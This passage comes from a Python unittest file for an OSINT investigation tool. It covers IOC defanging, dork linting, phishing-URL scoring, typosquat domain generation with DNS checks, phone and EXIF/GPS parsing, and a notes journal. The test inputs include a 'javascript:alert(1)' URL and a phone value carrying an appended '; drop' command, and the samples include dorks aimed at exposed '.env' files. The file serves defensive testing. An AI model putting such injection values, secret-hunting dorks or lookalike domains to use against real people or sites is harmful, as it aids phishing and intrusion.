        self.assertEqual(get("/api/iocs?text=")["total"], 0)
        d = get("/api/ip?q=8.8.8.8")
        self.assertEqual((d["kind"], len(d["links"])), ("address", 8))
        self.assertEqual(get("/api/ip?q=10.0.0.0%2F8")["kind"], "network")
        get("/api/ip?q=nope", 400)

    def test_cli(self):
        r = run(["--iocs", "-"], "hxxps://evil[.]com 1.2.3.4 CVE-2021-44228")
        self.assertEqual(r.returncode, 0)
        out = r.stdout.decode("utf-8")
        self.assertIn("evil[.]com", out)
        self.assertIn("CVE-2021-44228", out)
        self.assertEqual(run(["--iocs", "semmi"]).returncode, 1)
        self.assertEqual(run(["--iocs"]).returncode, 1)
        self.assertEqual(run(["--defang", "https://a.com"]).stdout.decode().strip(), "hxxps://a[.]com")
        self.assertEqual(run(["--refang", "hxxps://a[.]com"]).stdout.decode().strip(), "https://a.com")
        r = run(["--ip", "192.168.0.0/22"])
        self.assertEqual(r.returncode, 0)
        self.assertIn("1 022", r.stdout.decode("utf-8"))
        self.assertEqual(run(["--ip", "300.1.1.1"]).returncode, 1)
        self.assertEqual(run(["--ip"]).returncode, 1)

    def test_menus(self):
        t = InteractiveBase(); t.drive = InteractiveBase.drive.__get__(t)
        out, _, _ = t.drive(dork.action_iocs, ["see 1.2.3.4 and evil.com", "", ""])
        self.assertIn("1[.]2[.]3[.]4", out)
        out, cp, og = t.drive(dork.action_ip, ["rossz", "8.8.8.8", "1", "0"])
        self.assertIn("Invalid IP", out)
        og.assert_called_once_with("https://www.shodan.io/host/8.8.8.8")
        out, _, og = t.drive(dork.action_ip, ["10.0.0.1", ""])
        self.assertIn("Non-public address", out)
        og.assert_not_called()


class TestLintUrlHash(unittest.TestCase):
    def levels(self, q):
        return [l for l, _ in dork.lint_dork(q)]

    def test_library_is_clean(self):
        for domain in (None, "acme.hu"):
            for _, d, _ in dork.all_dorks(domain):
                self.assertEqual(dork.lint_dork(d), [], d)
        for _, ex, _ in dork.OPERATORS:
            self.assertEqual(dork.lint_dork(ex), [], ex)
        self.assertEqual(dork.lint_dork(dork.build_query(site="x.com", intitle="index of", exclude="a")), [])

    def test_lint_rules(self):
        self.assertEqual(self.levels(""), ["error"])
        self.assertIn("error", self.levels('"nyitott'))
        self.assertIn("error", self.levels("(a OR b"))
        self.assertIn("error", self.levels("site: example.com"))
        self.assertIn("error", self.levels('intitle: "x"'))
        self.assertIn("error", self.levels("cache:example.com"))
        self.assertIn("error", self.levels("related:example.com"))
        self.assertIn("warn", self.levels('filename:.env "x"'))
        self.assertIn("warn", self.levels("hostname:x.com"))
        self.assertIn("warn", self.levels("zzz:abc"))
        self.assertIn("warn", self.levels("a or b"))
        self.assertIn("info", self.levels("a AND b"))
        self.assertIn("error", self.levels("x - y"))
        self.assertIn("error", self.levels("OR foo"))
        self.assertIn("error", self.levels("foo OR"))
        self.assertIn("warn", self.levels("site:https://x.com"))
        self.assertIn("warn", self.levels("filetype:.pdf"))
        self.assertIn("warn", self.levels(" ".join(["w"] * 40)))
        # not operators: URLs, words inside quotes, exclusions
        self.assertEqual(dork.lint_dork('inurl:"http://x.com/a:b"'), [])
        self.assertEqual(dork.lint_dork('"cache: a or b"'), [])
        self.assertEqual(dork.lint_dork("password -site:google.com"), [])

    def flags(self, u):
        return " | ".join(m for _, m in dork.analyze_url(u)["flags"])

    def test_url_analysis(self):
        a = dork.analyze_url("https://www.paypal.com/signin")
        self.assertEqual((a["risk"], a["flags"]), ("low", []))
        a = dork.analyze_url("hxxp://paypal-login.secure-update[.]xyz:8080/a?next=https://evil.com")
        self.assertEqual(a["risk"], "high")
        f = self.flags("hxxp://paypal-login.secure-update[.]xyz:8080/a?next=https://evil.com")
        for needle in ("8080", "HTTP", ".xyz", "paypal", "next"):
            self.assertIn(needle, f)
        self.assertIn("IP address", self.flags("http://192.168.1.1/x"))
        self.assertIn("IP address", self.flags("http://[2001:db8::1]/x"))
        self.assertIn("@", self.flags("https://user@evil.com"))
        self.assertIn("shortener", self.flags("https://bit.ly/abc"))
        self.assertIn("pаypal.com", self.flags("https://xn--pypal-4ve.com"))   # Cyrillic а
        self.assertIn("xn--pple-43d.com", self.flags("https://аpple.com"))
        self.assertIn("subdomains", self.flags("https://a.b.c.d.e.example.com/"))
        self.assertNotIn("HTTP", self.flags("example.com/x"))                 # no scheme given
        a = dork.analyze_url("https://x.com/p%C3%A1th?q=%C3%A9&b=")
        self.assertEqual(dict(a["parts"])["Path"], "/páth")
        self.assertEqual(a["params"], [("q", "é"), ("b", "")])
        for bad in ("", "not a url", "javascript:alert(1)", "http://x", "evil", "http://"):
            self.assertIsNone(dork.analyze_url(bad), bad)

    def test_hash(self):
        import hashlib
        d = dict(dork.hash_bytes(b"hello"))
        self.assertEqual(d["MD5"], "5d41402abc4b2a76b9719d911017c592")
        self.assertEqual(d["SHA-1"], hashlib.sha1(b"hello").hexdigest())
        self.assertEqual(list(d), ["MD5", "SHA-1", "SHA-256", "SHA-512"])
        with tempfile.TemporaryDirectory() as t:
            p = os.path.join(t, "f.bin")
            data = os.urandom(3 * 1024 * 1024 + 7)          # crosses the 1 MiB chunk boundary
            with open(p, "wb") as f: f.write(data)
            self.assertEqual(dork.hash_file(p), dork.hash_bytes(data))
            r = run(["--hash", p])
            self.assertEqual(r.returncode, 0)
            self.assertIn(hashlib.sha256(data).hexdigest(), r.stdout.decode())
        r = run(["--hash", "-"], "hello")
        self.assertIn("5d41402abc4b2a76b9719d911017c592", r.stdout.decode())
        self.assertIn(d["SHA-512"], run(["--hash", "hello"]).stdout.decode())

    def test_web_and_cli(self):
        get = lambda p, st=200: (lambda r: (self.assertEqual(r[0], st, r[2][:200]), json.loads(r[2]))[1])(dork.web_route(p))
        self.assertEqual(get("/api/lint?q=site%3A+x")["issues"][0]["level"], "error")
        self.assertEqual(get("/api/lint?q=site%3Ax.com")["issues"], [])
        u = get("/api/url?u=" + urllib.parse.quote("https://bit.ly/x?a=1"))
        self.assertEqual((u["risk"], u["params"]), ("medium", [{"name": "a", "value": "1"}]))
        get("/api/url?u=nope", 400)
        h = get("/api/hash?text=hello")
        self.assertEqual((h["bytes"], h["hashes"][0]["value"]), (5, "5d41402abc4b2a76b9719d911017c592"))
        self.assertEqual(run(["--lint", "site:x.com"]).returncode, 0)
        self.assertEqual(run(["--lint", "cache:x.com"]).returncode, 1)
        self.assertEqual(run(["--url", "https://bit.ly/x"]).returncode, 0)
        self.assertEqual(run(["--url", "nope"]).returncode, 1)
        for f in ("--lint", "--url", "--hash"):
            self.assertEqual(run([f]).returncode, 1)

    def test_menus(self):
        t = InteractiveBase(); t.drive = InteractiveBase.drive.__get__(t)
        out, _, _ = t.drive(dork.action_lint, ["cache:x", ""])
        self.assertIn("discontinued", out)
        out, _, _ = t.drive(dork.action_url, ["nope", "https://bit.ly/x", ""])
        self.assertIn("Invalid URL", out)
        self.assertIn("shortener", out)
        out, _, _ = t.drive(dork.action_hash, ["hello", ""])
        self.assertIn("5d41402abc4b2a76b9719d911017c592", out)
        out, _, _ = t.drive(dork.action_builder, ["", "", "", "", "", "", "", "cache:x", "n", ""])
        self.assertIn("discontinued", out)


class TestTypoAndPhone(unittest.TestCase):
    def test_typo_domains(self):
        rows = dork.typo_domains("paypal.com")
        doms = [d for _, d in rows]
        self.assertEqual(len(doms), len(set(doms)))
        self.assertNotIn("paypal.com", doms)
        for expect in ("paypl.com", "paypall.com", "papyal.com", "paypa1.com", "paypal.net", "wwwpaypal.com",
                       "pay-pal.com", "login-paypal.com", "oaypal.com"):
            self.assertIn(expect, doms)
        for d in doms:
            for label in d.split("."):
                self.assertRegex(label, r"^[a-z0-9]([a-z0-9-]*[a-z0-9])?$", d)
        self.assertEqual({k for k, _ in rows}, {k for k, _ in dork.TYPO_KINDS})
        self.assertLessEqual(len(dork.typo_domains("averyveryverylongdomainname.com", limit=50)), 50)
        # public suffix and subdomain kept intact
        self.assertTrue(all(d.endswith(".co.uk") for k, d in dork.typo_domains("bbc.co.uk") if k != "tld"))
        self.assertIn("mail.gogle.com", [d for _, d in dork.typo_domains("https://mail.google.com/x")])
        self.assertNotIn("www.paypl.com", [d for _, d in dork.typo_domains("www.paypal.com")])
        self.assertIn("rnicrosoft.com", [d for _, d in dork.typo_domains("microsoft.com")])
        self.assertIn("modern.hu", [d for _, d in dork.typo_domains("rnodern.hu")])
        for bad in ("", "x", "not a domain", "a..b"):
            self.assertEqual(dork.typo_domains(bad), [], bad)
        for q, _ in dork.typo_dorks("bbc.co.uk"):
            self.assertIn("-site:bbc.co.uk", q)
            self.assertEqual(dork.lint_dork(q), [])

    ZONE = {"paypal.com": {"NS": ["ns1.paypal.com.", "ns2.paypal.com."], "MX": ["10 mx1.paypal.com."]},
            "paypl.com": {"NS": ["ns1.paypal.com."], "A": ["64.4.250.36"]},                                  # the owner's own
            "paypall.com": {"NS": ["ns1.sedoparking.com.", "ns2.sedoparking.com."], "A": ["91.195.240.94"]},  # parked
            "papyal.com": {"NS": ["ns1.evil-dns.net."], "A": ["203.0.113.9", "not-an-ip"], "MX": ["10 mail.papyal.com."]},
            "paypal.net": {"NS": [], "A": ["203.0.113.10"]},       # answers, but no name servers of its own: unclear
            "paypa1.com": "error",
            # seen live (CI, python.org): Above.com parks on abovedomains.com name servers with park-mx.above.com mail,
            # a null MX ("0 .") says the name takes no mail, and some zones answer junk such as "~"
            "payal.com": {"NS": ["ns1.abovedomains.com."], "MX": ["10 park-mx.above.com."]},
            "papal.com": {"NS": ["dns1.example-host.net."], "MX": ["10 park-mx.above.com."]},   # parked, seen on the mail server
            "paypa.com": {"NS": ["dns1.registrar-servers.com."], "A": ["198.51.100.7"], "MX": ["0 ."]},
            "pypal.com": {"NS": ["ns1.some-dns.net."], "MX": ["10 ~."]}}

    def zone_dns(self, calls):
        def dns(name, rtype, cache=True):
            calls.append((name, rtype, cache))
            z = self.ZONE.get(name)
            if z == "error": return {"error": "DNS is not reachable."}
            if z is None: return {"answers": [], "nx": True, "ad": False}
            return {"answers": z.get(rtype, []), "nx": False, "ad": False}
        return dns

    def test_typo_check(self):
        calls = []
        with mock.patch.object(dork, "dns_query", self.zone_dns(calls)):
            r = dork.typo_check("https://www.paypal.com/x")
        self.assertEqual(r["domain"], "paypal.com")
        self.assertEqual(r["checked"], len(dork.typo_domains("paypal.com")))
        self.assertEqual((r["registered"], r["unclear"], r["failed"], r["with_mail"], r["same_owner"], r["parked"], r["no_mail"]),
                         (7, 1, 1, 3, 1, 3, 1))
        self.assertEqual([x["domain"] for x in r["variants"][:7]],                 # worth a look first: not parked, not the owner's
                         ["papyal.com", "paypa.com", "pypal.com", "papal.com", "payal.com", "paypall.com", "paypl.com"])
        v = {x["domain"]: x for x in r["variants"]}
        self.assertEqual((v["paypa.com"]["mx"], v["paypa.com"]["null_mx"]), ([], True))     # "0 ." is not a mail server
        self.assertEqual((v["pypal.com"]["mx"], v["pypal.com"]["null_mx"]), ([], False))    # neither is "~"
        self.assertTrue(v["payal.com"]["parked"] and v["papal.com"]["parked"])
        self.assertFalse(v["papyal.com"]["null_mx"] or v["papyal.com"]["parked"])
        self.assertEqual((v["papyal.com"]["mx"], v["papyal.com"]["a"], v["papyal.com"]["ns"]),
                         (["mail.papyal.com"], ["203.0.113.9"], ["ns1.evil-dns.net"]))
        self.assertEqual(v["papyal.com"]["label"], "Swapped letters")
        self.assertTrue(v["paypl.com"]["same_owner"] and not v["paypl.com"]["parked"])
        self.assertTrue(v["paypall.com"]["parked"] and not v["paypall.com"]["same_owner"])
        self.assertIsNone(v["paypal.net"]["registered"])
        self.assertEqual(v["paypa1.com"]["error"], "DNS is not reachable.")
        self.assertIs(v["pay-pal.com"]["registered"], False)
        self.assertEqual(r["own"], {"ns": ["ns1.paypal.com", "ns2.paypal.com"], "mx": ["mx1.paypal.com"]})
        self.assertTrue(all(c[2] is False for c in calls))                       # never from the cache: "registered now"
        self.assertEqual([c[1] for c in calls if c[0] == "pay-pal.com"], ["NS"])  # a free name costs one question
        json.dumps(r)
        calls = []
        with mock.patch.object(dork, "dns_query", self.zone_dns(calls)):        # a subdomain: checked on its registrable domain
            r = dork.typo_check("mail.paypal.com")
        self.assertEqual((r["variants"][0]["domain"], r["variants"][0]["ascii"]), ("mail.papyal.com", "papyal.com"))
        self.assertNotIn("mail.papyal.com", [c[0] for c in calls])
        self.assertEqual(dork.typo_check("not a domain"), {"error": "Invalid domain."})

    def test_typo_check_route_and_cli(self):
        with mock.patch.object(dork, "dns_query", self.zone_dns([])):
            st, _ct, body, _h = dork.web_route("/api/typocheck?domain=paypal.com")
            self.assertEqual((st, json.loads(body)["registered"]), (200, 7))
            buf = io.StringIO()
            with mock.patch.object(sys, "argv", ["dork.py", "--typo", "paypal.com", "--check"]), redirect_stdout(buf):
                rc = dork.cli_main()
            dork.CLI_MODE = False
        out = buf.getvalue()
        self.assertEqual(rc, 0)
        for part in ("Registered now (DNS): 7 of", "papyal.com", "mail server", "same servers as the original", "parked or for sale",
                     "no mail (null MX)", "1 say they take no mail (null MX)", "3 on parking or for-sale servers",
                     "Registered is not the same as malicious", "1 unclear", "1 not checked (DNS error)"):
            self.assertIn(part, out)
        self.assertEqual(dork.web_route("/api/typocheck?domain=x")[0], 400)
        with mock.patch.object(dork, "dns_query", lambda *a, **k: {"error": "down"}):
            self.assertEqual(dork.web_route("/api/typocheck?domain=paypal.com")[0], 502)
        page = dork.WEB_PAGE
        for part in ('id="typo-check"', "checkTypo", "renderTypoCheck", "Typosquatting: “Find registered”", "urlscan.io/domain/"):
            self.assertIn(part, page)
        self.assertIn("/api/typocheck", dork._HEAVY_ROUTES)

    def test_phone(self):
        p = dork.phone_info("+36 30 123 4567")
        f = dict(p["facts"])
        self.assertEqual((p["e164"], f["Type"], f["Domestic format"]), ("+36301234567", "mobile", "06 30 123 4567"))
        self.assertIn("Telekom", f["Note"])
        for same in ("06301234567", "06-30-123-4567", "0036 30 123 4567", "+36 (30) 123-4567", "06/30/1234567"):
            self.assertEqual(dork.phone_info(same)["e164"], "+36301234567", same)
        self.assertEqual(dict(dork.phone_info("06 1 234 5678")["facts"])["Note"], "Budapest")
        self.assertEqual(dict(dork.phone_info("06 46 123 456")["facts"])["Type"], "landline")
        self.assertEqual(dict(dork.phone_info("06 80 123 456")["facts"])["Type"], "toll-free")
        us = dork.phone_info("+1 (415) 555-0123")
        self.assertEqual((us["country"], dict(us["facts"])["International format"]), ("USA / Canada", "+1 (415) 555-0123"))
        self.assertIn("415-555-0123", us["variants"])
        self.assertEqual(dork.phone_info("+421 905 123 456")["country"], "Slovakia")   # 3-digit code wins
        self.assertEqual(dork.phone_info("+44 20 7946 0958")["country"], "United Kingdom")
        for bad in ("", "abc", "123456789", "+999 123456", "06 30 123 456", "06 30 123 45678", "06 1 234 567",
                    "+36 0301234567", "+1 2", "+36 30 123 4567; drop"):
            self.assertIsNone(dork.phone_info(bad), bad)
        for q, _ in p["dorks"] + us["dorks"]:
            self.assertEqual(dork.lint_dork(q), [], q)
        self.assertEqual(len(p["variants"]), len(set(p["variants"])))
        self.assertIn(("WhatsApp", "https://wa.me/36301234567"), p["links"])

    def test_web_and_cli(self):
        get = lambda p, st=200: (lambda r: (self.assertEqual(r[0], st, r[2][:200]), json.loads(r[2]))[1])(dork.web_route(p))
        t = get("/api/typo?domain=paypal.com&engine=bing")
        self.assertEqual(t["total"], sum(len(k["domains"]) for k in t["kinds"]))
        self.assertTrue(t["dorks"][0]["search_url"].startswith("https://www.bing.com/"))
        get("/api/typo?domain=x", 400)
        ph = get("/api/phone?q=" + urllib.parse.quote("+36 30 123 4567"))
        self.assertEqual((ph["e164"], ph["country"]), ("+36301234567", "Hungary"))
        self.assertGreaterEqual(len(ph["dorks"]), 12)  # Expanded: 16+ dorking options
        get("/api/phone?q=abc", 400)
        get("/api/phone", 400)
        r = run(["--typo", "paypal.com"])
        self.assertEqual(r.returncode, 0)
        self.assertIn("paypa1.com", r.stdout.decode())
        r = run(["--phone", "06", "30", "123", "4567"])
        self.assertEqual(r.returncode, 0)
        self.assertIn("+36301234567", r.stdout.decode())
        self.assertEqual(run(["--phone", "123"]).returncode, 1)
        self.assertEqual(run(["--typo", "x"]).returncode, 1)
        for f in ("--typo", "--phone"):
            self.assertEqual(run([f]).returncode, 1)

    def test_menus(self):
        t = InteractiveBase(); t.drive = InteractiveBase.drive.__get__(t)
        out, _, _ = t.drive(dork.action_typo, ["x", "paypal.com", "n", ""])
        self.assertIn("Invalid domain", out)
        self.assertIn("paypa1.com", out)
        self.assertNotIn("Registered now (DNS)", out)                           # "n": no lookup
        with mock.patch.object(dork, "dns_query", self.zone_dns([])):
            out, _, _ = t.drive(dork.action_typo, ["paypal.com", "y", ""])
        self.assertIn("Registered now (DNS): 7 of", out)
        out, _, _ = t.drive(dork.action_phone, ["123", "06301234567", "0"])
        self.assertIn("Invalid number", out)
        self.assertIn("Telekom", out)


def make_exif_jpeg(le=True, gps=True, south_west=False, dto="2023:04:30 18:22:05", offset=None, gps_when=None):
    """Minimal JPEG with an EXIF APP1 block (IFD0 -> Exif IFD + GPS IFD), built by hand.
    offset: OffsetTimeOriginal text such as "+02:00"; gps_when: ("2024:07:01", (h, m, s)) for GPSDateStamp + GPSTimeStamp."""
    import struct
    e = "<" if le else ">"

    def ifd(entries, start):
        """entries: (tag, type, count, payload bytes). Returns IFD bytes placed at offset 'start'."""
        head = struct.pack(e + "H", len(entries))
        data_off = start + 2 + 12 * len(entries) + 4
        body, extra = b"", b""
        for tag, typ, cnt, payload in entries:
            if len(payload) <= 4:
                body += struct.pack(e + "HHI", tag, typ, cnt) + payload.ljust(4, b"\0")
            else:
                body += struct.pack(e + "HHII", tag, typ, cnt, data_off + len(extra))
                extra += payload + (b"\0" if len(payload) % 2 else b"")
        return head + body + struct.pack(e + "I", 0) + extra

    asc = lambda t: (2, len(t.encode()) + 1, t.encode() + b"\0")
    rat = lambda *pairs: (5, len(pairs), b"".join(struct.pack(e + "II", a, b) for a, b in pairs))
    short = lambda v: (3, 1, struct.pack(e + "H", v))
    exif_entries = [(0x829A,) + rat((1, 250)), (0x829D,) + rat((56, 10)), (0x8827,) + short(400),
                    (0x9003,) + asc(dto), (0xA434,) + asc("EF50mm f/1.8 STM")]
    if offset: exif_entries.insert(4, (0x9011,) + asc(offset))
    gps_entries = [(1,) + asc("S" if south_west else "N"), (2,) + rat((47, 1), (29, 1), (528, 10)),
                   (3,) + asc("W" if south_west else "E"), (4,) + rat((19, 1), (2, 1), (24, 1)),
                   (5, 1, 1, b"\0"), (6,) + rat((1205, 10))]
    if gps_when: gps_entries += [(7,) + rat(*((v, 1) for v in gps_when[1])), (29,) + asc(gps_when[0])]
    # layout: header(8) | IFD0 | Exif IFD | GPS IFD
    def build(exif_off, gps_off):
        entries = [(0x010F,) + asc("Canon"), (0x0110,) + asc("EOS 80D Ő"), (0x0112,) + short(1),
                   (0x8769, 4, 1, struct.pack(e + "I", exif_off))]
        if gps: entries.append((0x8825, 4, 1, struct.pack(e + "I", gps_off)))
        return ifd(entries, 8)
    exif_off = 8 + len(build(0, 0))            # IFD0 size does not depend on the offsets
    ex = ifd(exif_entries, exif_off)
    gps_off = exif_off + len(ex)
    tiff = (b"II*\0" if le else b"MM\0*") + struct.pack(e + "I", 8) + build(exif_off, gps_off) + ex
    if gps: tiff += ifd(gps_entries, gps_off)
    app1 = b"Exif\0\0" + tiff
    return b"\xff\xd8" + b"\xff\xe0\x00\x10JFIF\0\x01\x01\0\0\x01\0\x01\0\0" + \
        b"\xff\xe1" + struct.pack(">H", len(app1) + 2) + app1 + b"\xff\xda\x00\x02" + b"\xff\xd9"


class TestExifTimeNotes(unittest.TestCase):
    def test_exif(self):
        for le in (True, False):
            ex = dork.parse_exif(make_exif_jpeg(le=le))
            f = dict(ex["fields"])
            self.assertEqual((f["Make"], f["Model"], f["Orientation"]), ("Canon", "EOS 80D Ő", "1"))
            self.assertEqual((f["Exposure"], f["Aperture"], f["ISO"]), ("1/250 s", "f/5.6", "400"))
            self.assertEqual((f["Taken"], f["Lens"]), ("2023:04:30 18:22:05", "EF50mm f/1.8 STM"))
            self.assertEqual(ex["gps"], (47.498, 19.04))
            self.assertEqual((f["GPS"], f["Altitude"]), ("47.498, 19.04", "120.5 m"))
        ex = dork.parse_exif(make_exif_jpeg(south_west=True))
        self.assertEqual(ex["gps"], (-47.498, -19.04))
        ex = dork.parse_exif(make_exif_jpeg(gps=False))
        self.assertIsNone(ex["gps"])
        self.assertNotIn("GPS", dict(ex["fields"]))
        tiff = make_exif_jpeg()[2 + 18 + 4 + 6:]               # bare TIFF works too
        self.assertEqual(dork.parse_exif(tiff)["gps"], (47.498, 19.04))
        self.assertEqual(dork.gps_links(47.498, 19.04)[0][1], "https://www.google.com/maps?q=47.498,19.04")

    def test_exif_never_raises(self):
        import random
        rnd = random.Random(5)
        seeds = [make_exif_jpeg(), make_exif_jpeg(le=False)]
        for _ in range(3000):
            b = bytearray(rnd.choice(seeds))
            for _ in range(rnd.randint(1, 20)): b[rnd.randrange(len(b))] = rnd.randrange(256)
            dork.parse_exif(bytes(b[:rnd.randint(0, len(b))]))
        for bad in (b"", b"\xff\xd8", b"\xff\xd8\xff\xd9", b"II*\0", b"GIF89a", b"\x89PNG\r\n\x1a\n"):
            self.assertIsNone(dork.parse_exif(bad))

    def test_time(self):
        import datetime
        U = datetime.timezone.utc
        now = datetime.datetime(2026, 1, 1, tzinfo=U)
        row = lambda q, k: dict(dork.parse_time(q, now)["rows"])[k]
        for q in ("1700000000", "1700000000000", "1700000000000000", "133444736000000000", "13344473600000000",
                  "2023-11-14T22:13:20Z", "2023-11-14 23:13:20", "2023:11:14 23:13:20",
                  "2023-11-15T03:43:20+05:30", "Tue, 14 Nov 2023 22:13:20 +0000"):
            self.assertEqual(row(q, "UTC"), "2023-11-14 22:13:20 UTC", q)
            self.assertEqual(row(q, "Unix (s)"), "1700000000", q)
        self.assertEqual(row("1700000000", "Windows FILETIME"), "133444736000000000")
        self.assertEqual(row("1700000000", "Budapest"), "2023-11-14 23:13:20 CET (UTC+1)")
        self.assertEqual(row("1700000000", "New York"), "2023-11-14 17:13:20 EST (UTC-5)")
        self.assertEqual(row("1700000000", "Day"), "Tuesday, week 46, day 318 of the year")
        self.assertEqual(row("1700000000", "Relative"), "2 years ago")
        self.assertEqual(row("1800000000", "Relative"), "in 1 year")
        self.assertEqual(row("2024-07-01 12:00", "UTC"), "2024-07-01 10:00:00 UTC")     # summer time
        self.assertEqual(row("2024-07-01 12:00", "New York"), "2024-07-01 06:00:00 EDT (UTC-4)")
        self.assertEqual(row("now", "Relative"), "now")
        self.assertEqual(row("2024-03-31", "UTC"), "2024-03-30 23:00:00 UTC")
        for bad in ("", "abc", "2024-13-01", "2024-02-30 10:00", "99999999999999999999", "1" * 70):
            self.assertIsNone(dork.parse_time(bad), bad)

    def test_dst_rules(self):
        import datetime
        U = datetime.timezone.utc
        # EU: last Sunday of March / October at 01:00 UTC; US: 2nd Sunday of March / 1st Sunday of November
        self.assertEqual(dork._zone_offset("eu", datetime.datetime(2025, 3, 30, 0, 59, tzinfo=U))[0], 1)
        self.assertEqual(dork._zone_offset("eu", datetime.datetime(2025, 3, 30, 1, 0, tzinfo=U))[0], 2)
        self.assertEqual(dork._zone_offset("eu", datetime.datetime(2025, 10, 26, 0, 59, tzinfo=U))[0], 2)
        self.assertEqual(dork._zone_offset("eu", datetime.datetime(2025, 10, 26, 1, 0, tzinfo=U))[0], 1)
        self.assertEqual(dork._zone_offset("us", datetime.datetime(2025, 3, 9, 6, 59, tzinfo=U))[0], -5)
        self.assertEqual(dork._zone_offset("us", datetime.datetime(2025, 3, 9, 7, 0, tzinfo=U))[0], -4)
        self.assertEqual(dork._zone_offset("us", datetime.datetime(2025, 11, 2, 6, 0, tzinfo=U))[0], -5)
        self.assertEqual(dork._zone_offset("us", datetime.datetime(2005, 4, 3, 7, 0, tzinfo=U))[0], -4)
        try:
            from zoneinfo import ZoneInfo
            zones = (("eu", ZoneInfo("Europe/Budapest")), ("us", ZoneInfo("America/New_York")))
        except Exception:       # no tz database (Windows without tzdata): the fixed checks above suffice
            return
        t = datetime.datetime(1997, 1, 1, tzinfo=U)
        while t.year < 2040:
            for k, z in zones:
                self.assertEqual(dork._zone_offset(k, t)[0] * 3600, t.astimezone(z).utcoffset().total_seconds(), (k, t))
            t += datetime.timedelta(hours=37)

    def test_notes(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "n.md")
            self.assertEqual(dork.read_notes(p), [])
            line = dork.add_note("  első \n bejegyzés ", p)
            self.assertRegex(line, r"^- \*\*\d{4}-\d\d-\d\d \d\d:\d\d\*\* első bejegyzés$")
            dork.add_note("második", p)
            self.assertEqual(len(dork.read_notes(p)), 2)
            self.assertTrue(read(p).startswith("# OSINT investigation log\n\n- "))
            with self.assertRaises(ValueError): dork.add_note("   ", p)
            env = dict(ENV, OSINT_VAULT_NOTES=p)
            r = subprocess.run([sys.executable, SCRIPT, "--note", "harmadik", "sor"], env=env, stdout=subprocess.PIPE, timeout=30)
            self.assertEqual(r.returncode, 0)
            r = subprocess.run([sys.executable, SCRIPT, "--notes"], env=env, stdout=subprocess.PIPE, timeout=30)
            self.assertEqual(r.stdout.decode("utf-8").count("\n"), 3)
            self.assertIn("harmadik sor", r.stdout.decode("utf-8"))
            with mock.patch.dict(os.environ, {"OSINT_VAULT_NOTES": p}):
                t = InteractiveBase(); t.drive = InteractiveBase.drive.__get__(t)
                out, _, _ = t.drive(dork.action_notes, ["negyedik", "0"])
                self.assertIn("harmadik sor", out)
                self.assertIn("Saved", out)
            self.assertEqual(len(dork.read_notes(p)), 4)

    @unittest.skipUnless(shutil.which("node"), "node is not installed")
    def test_journal_page_js(self):
        """The browser journal (localStorage), run in node: add, Markdown export, import of its own file and of the file
        --note writes, merge without duplicates, filter, and a browser that refuses to store."""
        with tempfile.TemporaryDirectory() as d:
            cli = os.path.join(d, "osint-log.md")
            dork.add_note("from the command line https://example.com/x", cli)
            js = page_js("notes", "saveNotes", "stamp", "addNote", "NOTE_LINE", "parseNotesMd", "mergeNotes", "filterNotes", "notesMarkdown")
            prog = """
const store = {}; let refuse = false;
globalThis.localStorage = {getItem: (k) => (k in store ? store[k] : null),
                           setItem: (k, v) => { if (refuse) throw new Error("QuotaExceededError"); store[k] = String(v); }};
""" + js + """
const o = {};
o.empty = addNote("   \\n ");
o.added = addNote("  first \\n  entry  ");
addNote("second https://example.org/a?b=1");
o.list = notes(); o.md = notesMarkdown(); o.round = parseNotesMd(o.md);
o.cli = parseNotesMd(require("fs").readFileSync(process.argv[2], "utf8"));
o.junk = parseNotesMd("# title\\n\\n- no time\\n- **2026-01-01** short\\n* **2026-01-01 10:00** star\\n- **2026-01-01 10:00**   \\n");
o.merged = mergeNotes(o.list, o.cli.concat(o.list, [{t: "2000-01-01 00:00", text: "old"}]));
o.again = mergeNotes(o.merged.list, o.round).added;
o.hit = filterNotes(o.merged.list, "EXAMPLE.org second").map(([n, i]) => o.merged.list[i].text);
o.none = filterNotes(o.merged.list, "nothing-like-this").length;
refuse = true; o.refused = addNote("x");
localStorage.getItem = () => "{not json"; o.broken = notes();
console.log(JSON.stringify(o));
"""
            f = os.path.join(d, "journal.js")
            with open(f, "w", encoding="utf-8") as fh: fh.write(prog)
            r = subprocess.run(["node", f, cli], stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=60)
            self.assertEqual(r.returncode, 0, r.stderr.decode("utf-8", "replace"))
            o = json.loads(r.stdout.decode("utf-8"))
            line = r"^- \*\*\d{4}-\d\d-\d\d \d\d:\d\d\*\* \S.*$"            # the line add_note (command line) writes
            self.assertIs(o["empty"], False)
            self.assertIs(o["added"], True)
            self.assertEqual([n["text"] for n in o["list"]], ["first entry", "second https://example.org/a?b=1"])
            self.assertTrue(o["md"].startswith("# OSINT investigation journal\n\n"))
            for l in o["md"].splitlines()[2:]: self.assertRegex(l, line)
            self.assertEqual(o["round"], o["list"])                                  # its own download imports back unchanged
            cli_line = dork.read_notes(cli)[0]
            self.assertEqual(o["cli"], [{"t": cli_line[4:20], "text": "from the command line https://example.com/x"}])
            self.assertEqual(o["junk"], [])
            self.assertEqual(o["merged"]["added"], 2)                                # the copies of its own entries are skipped
            ts = [n["t"] for n in o["merged"]["list"]]
            self.assertEqual((len(ts), ts, o["merged"]["list"][0]["text"]), (4, sorted(ts), "old"))
            self.assertEqual(o["again"], 0)
            self.assertEqual(o["hit"], ["second https://example.org/a?b=1"])        # every word, any case
            self.assertEqual(o["none"], 0)
            self.assertIs(o["refused"], False)                                       # storage off or full: not "saved"
            self.assertEqual(o["broken"], [])
            web = os.path.join(d, "web.md")                                          # and the command line reads the web download
            with open(web, "w", encoding="utf-8") as fh: fh.write(o["md"])
            self.assertEqual(len(dork.read_notes(web)), 2)
        page = dork.WEB_PAGE
        for part in ('id="notes-filter"', 'id="notes-import"', "importNotes", "addNoteFromBox", "Write something first."):
            self.assertIn(part, page)

    def test_web_cli_menus(self):
        get = lambda p, st=200: (lambda r: (self.assertEqual(r[0], st, r[2][:200]), json.loads(r[2]))[1])(dork.web_route(p))
        t = get("/api/time?q=1700000000")
        self.assertEqual(t["utc"], "2023-11-14T22:13:20+00:00")
        self.assertEqual(t["rows"][1], {"name": "UTC", "value": "2023-11-14 22:13:20 UTC"})
        get("/api/time?q=abc", 400)
        page = dork.web_route("/")[2].decode("utf-8")
        for needle in ('id="tab-exif"', 'id="tab-time"', 'id="tab-notes"', "function parseExif", "function noteBtn"):
            self.assertIn(needle, page)
        with tempfile.TemporaryDirectory() as d:
            img = os.path.join(d, "a.jpg")
            with open(img, "wb") as f: f.write(make_exif_jpeg())
            r = run(["--exif", img])
